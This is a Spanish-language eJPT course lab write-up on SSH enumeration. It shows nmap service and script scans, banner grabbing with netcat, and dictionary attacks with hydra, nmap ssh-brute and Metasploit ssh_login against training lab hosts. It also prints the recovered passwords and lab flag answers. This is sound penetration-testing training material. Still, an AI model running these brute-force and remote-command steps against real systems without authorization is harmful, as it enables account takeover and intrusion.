---
title: "Enumeración SSH"
aliases:
  - "SSH Enum"
  - "SSH Enumeration"
  - "eJPT - Enumeración SSH"
course: eJPT
module: "1. Assessment Methodologies & Auditing"
type: lab
tags:
  - ine/ejpt/enumeration
  - ine/ejpt/ssh
  - tipo/lab
lang: es
---

# 🔬 Enumeración SSH

> **Navegación:** [Inicio](../../../README.md) › [eJPT](../../README.md) › [1. Metodologías de Evaluación y Auditoría](../README.md) › [Enumeración](../3-enumeration.md)

**`SSH`** (**S**ecure **Sh**ell Protocol) es un protocolo criptográfico de red para *operar servicios de red de forma segura* sobre una red no confiable, basado en un modelo _cliente-servidor_.

El puerto TCP predeterminado de SSH es **`22`**.

```bash
sudo nmap -p22 -sV -sC -O <TARGET_IP>
```

## Lab 1

> [!example]- 🔬 [SSH Recon: Basic](https://attackdefense.com/challengedetails?cid=526)
> - IP objetivo: `192.8.3.3`
> - Enumeración de un servidor [OpenSSH](https://www.openssh.com/)

```bash
ip -br -c a
	eth1@if130369   UP   192.8.3.2/24 
```

- La IP objetivo es `192.8.3.3`

```bash
nmap -sV 192.8.3.3
```

```bash
22/tcp open  ssh   OpenSSH 7.2p2 Ubuntu 4ubuntu2.6 (Ubuntu Linux; protocol 2.0)
MAC Address: 02:42:C0:08:03:03 (Unknown)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

![](assets/image-20230216140800111.png)

> [!tip] Versión del servidor SSH
> La versión del servidor SSH es `OpenSSH 7.2p2 Ubuntu 4ubuntu2.6`.

### [nc](https://docs.oracle.com/cd/E36784_01/html/E36870/netcat-1.html)

> [!info] nc (netcat)
> La *navaja suiza de TCP/IP*: herramienta que lee y escribe datos a través de conexiones de red.

- Obtener el banner y comprobar la versión del servidor SSH usando `nc` (`netcat`)

```bash
nc 192.8.3.3 22
```

```bash
SSH-2.0-OpenSSH_7.2p2 Ubuntu-4ubuntu2.6
```

### [ssh](https://www.geeksforgeeks.org/ssh-command-in-linux-with-examples/)

> [!info] ssh
> Establece una conexión segura y cifrada con el host remoto.

- Obtener el banner SSH previo al inicio de sesión

```bash
ssh root@192.8.3.3 22
```

![ssh](assets/image-20230216142302621.png)

> [!tip] Banner SSH
> El banner SSH es `Welcome to attack defense ssh recon lab!!`

- Usar el [script ssh2-enum-algos de Nmap](https://nmap.org/nsedoc/scripts/ssh2-enum-algos.html) para listar los algoritmos soportados por SSH

```bash
nmap --script ssh2-enum-algos 192.8.3.3
```

```bash
PORT   STATE SERVICE
22/tcp open  ssh
| ssh2-enum-algos: 
|   kex_algorithms: (6)
|       curve25519-sha256@libssh.org
|       ecdh-sha2-nistp256
|       ecdh-sha2-nistp384
|       ecdh-sha2-nistp521
|       diffie-hellman-group-exchange-sha256
|       diffie-hellman-group14-sha1
|   server_host_key_algorithms: (5)
|       ssh-rsa
|       rsa-sha2-512
|       rsa-sha2-256
|       ecdsa-sha2-nistp256
|       ssh-ed25519
|   encryption_algorithms: (6)
|       chacha20-poly1305@openssh.com
|       aes128-ctr
|       aes192-ctr
|       aes256-ctr
|       aes128-gcm@openssh.com
|       aes256-gcm@openssh.com
|   mac_algorithms: (10)
|       umac-64-etm@openssh.com
|       umac-128-etm@openssh.com
|       hmac-sha2-256-etm@openssh.com
|       hmac-sha2-512-etm@openssh.com
|       hmac-sha1-etm@openssh.com
|       umac-64@openssh.com
|       umac-128@openssh.com
|       hmac-sha2-256
|       hmac-sha2-512
|       hmac-sha1
|   compression_algorithms: (2)
|       none
|_      zlib@openssh.com
```

> [!tip] Algoritmos de cifrado soportados
> Hay `6` *encryption_algorithms* soportados.

- Usar el [script ssh-hostkey de Nmap](https://nmap.org/nsedoc/scripts/ssh-hostkey.html) para mostrar la clave completa del servidor SSH objetivo

```bash
nmap --script ssh-hostkey --script-args ssh_hostkey=full 192.8.3.3
```

```bash
22/tcp open  ssh
| ssh-hostkey: 
|   ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQC1fkJK7F8yxf3vewEcLYHljBnKTAiRqzFxkFo6lqyew73ATL2Abyh6at/oOmBSlPI90rtAMA6jQGJ+0HlHgf7mkjz5+CBo9j2VPu1bejYtcxpqpHcL5Bp12wgey1zup74fgd+yOzILjtgbnDOw1+HSkXqN79d+4BnK0QF6T9YnkHvBhZyjzIDmjonDy92yVBAIoB6Rdp0w7nzFz3aN9gzB5MW/nSmgc4qp7R6xtzGaqZKp1H3W3McZO3RELjGzvHOdRkAKL7n2kyVAraSUrR0Oo5m5e/sXrITYi9y0X6p2PTUfYiYvgkv/3xUF+5YDDA33AJvv8BblnRcRRZ74BxaD
|   ecdsa-sha2-nistp256 AAAAE2VjZHNhLXNoYTItbmlzdHAyNTYAAAAIbmlzdHAyNTYAAABBBB0cJ/kSOXBWVIBA2QH4UB6r7nFL5l7FwHubbSZ9dIs2JSmn/oIgvvQvxmI5YJxkdxRkQlF01KLDmVgESYXyDT4=
|_  ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIKuZlCFfTgeaMC79zla20ZM2q64mjqWhKPw/2UzyQ2W/
```

> [!tip] Clave `ssh-rsa` del host
> La clave `ssh-rsa` completa del host es `AAAAB3NzaC1yc2EAAAADAQABAAABAQC1fkJK7F8yxf3vewEcLYHljBnKTAiRqzFxkFo6lqyew73ATL2Abyh6at/oOmBSlPI90rtAMA6jQGJ+0HlHgf7mkjz5+CBo9j2VPu1bejYtcxpqpHcL5Bp12wgey1zup74fgd+yOzILjtgbnDOw1+HSkXqN79d+4BnK0QF6T9YnkHvBhZyjzIDmjonDy92yVBAIoB6Rdp0w7nzFz3aN9gzB5MW/nSmgc4qp7R6xtzGaqZKp1H3W3McZO3RELjGzvHOdRkAKL7n2kyVAraSUrR0Oo5m5e/sXrITYi9y0X6p2PTUfYiYvgkv/3xUF+5YDDA33AJvv8BblnRcRRZ74BxaD`

- Usar el [script ssh-auth-methods de Nmap](https://nmap.org/nsedoc/scripts/ssh-auth-methods.html) para mostrar los métodos de autenticación soportados

```bash
nmap -p22 --script ssh-auth-methods --script-args="ssh.user=student" 192.8.3.3
```

```
22/tcp open  ssh
| ssh-auth-methods: 
|_  Supported authentication methods: none_auth

```

```bash
nmap -p22 --script ssh-auth-methods --script-args="ssh.user=admin" 192.8.3.3
```

```bash
22/tcp open  ssh
| ssh-auth-methods: 
|   Supported authentication methods: 
|     publickey
|_    password
```

![nmap ssh-auth-methods](assets/image-20230216145445323.png)

> [!tip] Métodos de autenticación soportados
> - Para el usuario *`student`* se utiliza el método de autenticación `none_auth`.
> - Para el usuario *`admin`* se utilizan los métodos de autenticación `publickey` y `password`.

```bash
ssh student@192.8.3.3
```

```bash
student@victim-1:~$ ls
	FLAG
student@victim-1:~$ cat FLAG
```

- O usar el [script ssh-run de Nmap](https://nmap.org/nsedoc/scripts/ssh-run.html) para ejecutar un comando remoto en el servidor SSH

```bash
nmap --script=ssh-run --script-args="ssh-run.cmd=cat /home/student/FLAG, ssh-run.username=student, ssh-run.password=" 192.8.3.3
```

```bash
NSE: [ssh-run] Authenticated
NSE: [ssh-run] Running command: cat /home/student/FLAG
NSE: [ssh-run] Output of command: {FLAG_content}

Nmap scan report for target-1 (192.8.3.3)
Host is up (0.000011s latency).
Not shown: 999 closed ports
PORT   STATE SERVICE
22/tcp open  ssh
| ssh-run: 
|   output: 
|_    {FLAG_content}\x0D
```

> [!success]- Revelar Flag - `/home/student/FLAG` es: 🚩
> `e1e3c0c9d409f594afdb18fe9ce0ffec`
>
> ![](assets/image-20230216150059388.png)

## Lab 2

> [!example]- 🔬 [SSH Recon: Dictionary Attack](https://attackdefense.com/challengedetails?cid=527)
> - IP objetivo: `192.230.83.3`
> - Enumeración detallada de `SSH`

```bash
ip -br -c a
	eth1@if130414   UP   192.230.83.2/24
```

- La IP objetivo es `192.230.83.3`

```bash
nmap -sV 192.230.83.3
```

```bash
22/tcp open  ssh   OpenSSH 7.2p2 Ubuntu 4ubuntu2.6 (Ubuntu Linux; protocol 2.0)
```

- Usar `hydra` para encontrar la contraseña del usuario *student*

```bash
gzip -d /usr/share/wordlists/rockyou.txt.gz
```

```bash
hydra -l student -P /usr/share/wordlists/rockyou.txt 192.230.83.3 ssh
```

```bash
[DATA] attacking ssh://192.230.83.3:22/
[STATUS] 180.00 tries/min, 180 tries in 00:01h, 14344223 to do in 1328:11h, 16 active
[22][ssh] host: 192.230.83.3   login: student   password: friend
1 of 1 target successfully completed, 1 valid password found
```

![Brute force con Hydra](assets/image-20230216151839392.png)

> [!tip] Contraseña de `student`
> La contraseña de *student* es `friend`.

- Usar el [script ssh-brute de Nmap](https://nmap.org/nsedoc/scripts/ssh-brute.html) para realizar brute force de contraseña para el usuario *administrator*

```bash
echo "administrator" > users
nmap -p22 --script=ssh-brute --script-args userdb=/root/users 192.230.83.3
```

```bash
22/tcp open  ssh
| ssh-brute: 
|   Accounts: 
|     administrator:sunshine - Valid credentials
|_  Statistics: Performed 27 guesses in 6 seconds, average tps: 4.5
```

![nmap ssh-brute](assets/image-20230216152315669.png)

> [!tip] Contraseña de `administrator`
> La contraseña de *administrator* es `sunshine`.

- Usar el módulo de Metasploit [`ssh_login`](https://www.rapid7.com/db/modules/auxiliary/scanner/ssh/ssh_login/) para realizar brute force de la contraseña de *root*

```bash
msfconsole
```

```bash
use auxiliary/scanner/ssh/ssh_login
set RHOSTS 192.230.83.3
set USERPASS_FILE /usr/share/wordlists/metasploit/root_userpass.txt
set STOP_ON_SUCCESS true
set VERBOSE true
exploit
```

```bash
[-] 192.230.83.3:22 - Failed: 'root:'
[!] No active DB -- Credential data will not be saved!
[-] 192.230.83.3:22 - Failed: 'root:!root'
[-] 192.230.83.3:22 - Failed: 'root:Cisco'
[-] 192.230.83.3:22 - Failed: 'root:NeXT'
[-] 192.230.83.3:22 - Failed: 'root:QNX'
[-] 192.230.83.3:22 - Failed: 'root:admin'
[+] 192.230.83.3:22 - Success: 'root:attack' 'uid=0(root) gid=0(root) groups=0(root) Linux victim-1 5.4.0-125-generic #141-Ubuntu SMP Wed Aug 10 13:42:03 UTC 2022 x86_64 x86_64 x86_64 GNU/Linux '
[*] Command shell session 1 opened (192.230.83.2:41621 -> 192.230.83.3:22) at 2023-02-16 14:25:47 +0000
[*] Scanned 1 of 1 hosts (100% complete)
[*] Auxiliary module execution completed
```

> [!success]- Revelar Flag - La contraseña de root es: 🚩
> `attack`
>
> ![Metasploit - ssh_login](assets/image-20230216152841859.png)

```bash
ssh root@192.230.83.3
```

```bash
root@192.230.83.3's password: # introducir la contraseña de root
Welcome to Ubuntu 16.04.5 LTS (GNU/Linux 5.4.0-125-generic x86_64)

 * Documentation:  https://help.ubuntu.com
 * Management:     https://landscape.canonical.com
 * Support:        https://ubuntu.com/advantage
SSH recon dictionary attack lab
```

![ssh - root](assets/image-20230216153349055.png)

> [!tip] Mensaje del día (MOTD)
> El mensaje del día es `SSH recon dictionary attack lab`.

------

